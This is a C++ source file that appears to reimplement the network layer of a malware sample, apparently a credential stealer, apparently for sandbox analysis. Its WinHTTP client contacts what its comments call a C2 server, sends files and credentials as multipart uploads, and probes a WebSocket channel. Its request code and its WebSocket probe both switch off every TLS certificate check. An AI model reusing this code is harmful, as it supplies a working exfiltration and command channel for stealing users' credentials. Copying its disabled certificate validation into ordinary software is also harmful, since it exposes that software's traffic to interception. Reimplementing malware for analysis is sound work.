// Windows HTTP transport: WinHTTP (no third-party DLL required).
// Builds multipart bodies by hand for the credential upload path.
#include "http_client.h"

#include <windows.h>
#include <winhttp.h>

#include <cctype>
#include <cwchar>
#include <sstream>

namespace mal::net {

namespace {
struct UrlParts {
    std::wstring host;
    INTERNET_PORT port = INTERNET_DEFAULT_HTTPS_PORT;
    std::wstring path;
    bool https = true;
};

UrlParts split_url(const std::string& url) {
    UrlParts p;
    std::string s = url;
    const size_t scheme = s.find("://");
    p.https = scheme != std::string::npos && s.compare(0, 5, "https") == 0;
    if (scheme != std::string::npos) s = s.substr(scheme + 3);
    const size_t slash = s.find('/');
    const std::string authority = slash == std::string::npos ? s : s.substr(0, slash);
    p.path = slash == std::string::npos ? L"/" : std::wstring(s.begin() + slash, s.end());
    const size_t colon = authority.find(':');
    if (colon == std::string::npos) {
        p.host.assign(authority.begin(), authority.end());
    } else {
        p.host.assign(authority.begin(), authority.begin() + colon);
        p.port = static_cast<INTERNET_PORT>(std::stoi(authority.substr(colon + 1)));
    }
    if (p.https && p.port == INTERNET_DEFAULT_HTTPS_PORT) p.port = INTERNET_DEFAULT_HTTPS_PORT;
    if (!p.https && p.port == INTERNET_DEFAULT_HTTPS_PORT) p.port = INTERNET_DEFAULT_HTTP_PORT;
    return p;
}

HttpResponse do_request(const std::string& url, const std::string& method,
                        const std::string& body, const std::string& content_type,
                        const std::map<std::string, std::string>& headers) {
    HttpResponse r;
    const UrlParts p = split_url(url);
    // The original's dynamically resolved HTTP client tolerates interception
    // certificates. Use NO_PROXY and relax TLS validation so the sandbox can
    // observe the same C2 traffic.
    HINTERNET session = WinHttpOpen(L"TesBot/1.0", WINHTTP_ACCESS_TYPE_NO_PROXY,
                                    WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) { r.error = "WinHttpOpen failed"; return r; }
    HINTERNET connect = WinHttpConnect(session, p.host.c_str(), p.port, 0);
    if (!connect) { r.error = "WinHttpConnect failed"; WinHttpCloseHandle(session); return r; }
    HINTERNET request = WinHttpOpenRequest(
        connect, std::wstring(method.begin(), method.end()).c_str(), p.path.c_str(),
        nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
        p.https ? WINHTTP_FLAG_SECURE : 0);
    if (!request) {
        r.error = "WinHttpOpenRequest failed";
        WinHttpCloseHandle(connect); WinHttpCloseHandle(session);
        return r;
    }
    // Accept intercepted/self-signed certificates (sandbox MITM).
    DWORD security_flags =
        SECURITY_FLAG_IGNORE_UNKNOWN_CA |
        SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE |
        SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
        SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
    WinHttpSetOption(request, WINHTTP_OPTION_SECURITY_FLAGS,
                     &security_flags, sizeof(security_flags));

    std::wstring hdrs;
    for (const auto& kv : headers)
        hdrs += std::wstring(kv.first.begin(), kv.first.end()) + L": " +
                std::wstring(kv.second.begin(), kv.second.end()) + L"\r\n";
    if (!content_type.empty())
        hdrs += L"Content-Type: " + std::wstring(content_type.begin(), content_type.end()) + L"\r\n";

    LPVOID body_ptr = body.empty() ? WINHTTP_NO_REQUEST_DATA
                                   : const_cast<char*>(body.data());
    DWORD body_len = static_cast<DWORD>(body.size());
    if (!WinHttpSendRequest(request, hdrs.empty() ? WINHTTP_NO_ADDITIONAL_HEADERS : hdrs.c_str(),
                            hdrs.empty() ? 0 : static_cast<DWORD>(hdrs.size()),
                            body_ptr, body_len, body_len, 0)) {
        r.error = "WinHttpSendRequest failed";
    } else if (WinHttpReceiveResponse(request, nullptr)) {
        DWORD status = 0, size = sizeof(status);
        WinHttpQueryHeaders(request, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                            WINHTTP_HEADER_NAME_BY_INDEX, &status, &size, WINHTTP_NO_HEADER_INDEX);
        r.status = static_cast<long>(status);
        char buffer[8192];
        DWORD read = 0;
        while (WinHttpReadData(request, buffer, sizeof(buffer), &read) && read > 0)
            r.body.append(buffer, read);
    } else {
        r.error = "WinHttpReceiveResponse failed";
    }
    WinHttpCloseHandle(request);
    WinHttpCloseHandle(connect);
    WinHttpCloseHandle(session);
    return r;
}
} // namespace

bool websocket_probe(const std::string& url) {
    const UrlParts p = split_url(url);
    HINTERNET session = WinHttpOpen(L"TesBot/1.0", WINHTTP_ACCESS_TYPE_NO_PROXY,
                                    WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) return false;
    HINTERNET connect = WinHttpConnect(session, p.host.c_str(), p.port, 0);
    if (!connect) { WinHttpCloseHandle(session); return false; }
    HINTERNET request = WinHttpOpenRequest(
        connect, L"GET", p.path.c_str(), nullptr, WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES, p.https ? WINHTTP_FLAG_SECURE : 0);
    if (!request) {
        WinHttpCloseHandle(connect); WinHttpCloseHandle(session);
        return false;
    }
    DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                  SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE |
                  SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                  SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
    WinHttpSetOption(request, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));
    DWORD upgrade = 1;
    WinHttpSetOption(request, WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET, &upgrade, sizeof(upgrade));

    LPCWSTR headers =
        L"Connection: Upgrade\r\n"
        L"Upgrade: websocket\r\n"
        L"Sec-WebSocket-Version: 13\r\n"
        L"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n";
    bool ok = WinHttpSendRequest(request, headers, static_cast<DWORD>(wcslen(headers)),
                                 WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    if (ok) ok = WinHttpReceiveResponse(request, nullptr);
    HINTERNET ws = ok ? WinHttpWebSocketCompleteUpgrade(request, 0) : nullptr;
    bool result = false;
    if (ws) {
        const char frame[] = "init";
        result = WinHttpWebSocketSend(
                     ws, WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE,
                     const_cast<char*>(frame), sizeof(frame) - 1) == 0;
        char buf[256];
        DWORD read = 0;
        WINHTTP_WEB_SOCKET_BUFFER_TYPE type{};
        WinHttpWebSocketReceive(ws, buf, sizeof(buf), &read, &type);
        WinHttpWebSocketClose(ws, 1000, nullptr, 0);
        WinHttpCloseHandle(ws);
    }
    WinHttpCloseHandle(request);
    WinHttpCloseHandle(connect);
    WinHttpCloseHandle(session);
    return result;
}

std::string url_encode(const std::string& s) {
    static const char* hex = "0123456789ABCDEF";
    std::string out;
    for (unsigned char c : s) {
        if (std::isalnum(c) || c == '-' || c == '_' || c == '.' || c == '~') out.push_back(c);
        else if (c == ' ') out.push_back('+');
        else { out.push_back('%'); out.push_back(hex[c >> 4]); out.push_back(hex[c & 15]); }
    }
    return out;
}

std::string json_escape(const std::string& s) {
    std::string out;
    for (char c : s) {
        if (c == '"' || c == '\\') out.push_back('\\');
        out.push_back(c);
    }
    return out;
}

HttpResponse http_get(const std::string& url,
                      const std::map<std::string, std::string>& headers) {
    return do_request(url, "GET", std::string(), std::string(), headers);
}

HttpResponse http_post_bytes(const std::string& url,
                             const std::vector<uint8_t>& body,
                             const std::string& content_type,
                             const std::map<std::string, std::string>& headers) {
    return do_request(url, "POST", std::string(body.begin(), body.end()), content_type, headers);
}

HttpResponse http_upload(const std::string& url,
                         const std::map<std::string, std::string>& fields,
                         const std::vector<std::pair<std::string, std::vector<uint8_t>>>& files) {
    const std::string boundary = "----TesBotBoundary7MA4YWxkTrZu0gW";
    std::string body;
    for (const auto& kv : fields) {
        body += "--" + boundary + "\r\nContent-Disposition: form-data; name=\"" +
                kv.first + "\"\r\n\r\n" + kv.second + "\r\n";
    }
    for (const auto& f : files) {
        body += "--" + boundary + "\r\nContent-Disposition: form-data; name=\"file\"; filename=\"" +
                f.first + "\"\r\nContent-Type: application/octet-stream\r\n\r\n";
        body.append(f.second.begin(), f.second.end());
        body += "\r\n";
    }
    body += "--" + boundary + "--\r\n";
    return do_request(url, "POST", body,
                      "multipart/form-data; boundary=" + boundary, {});
}

} // namespace mal::net
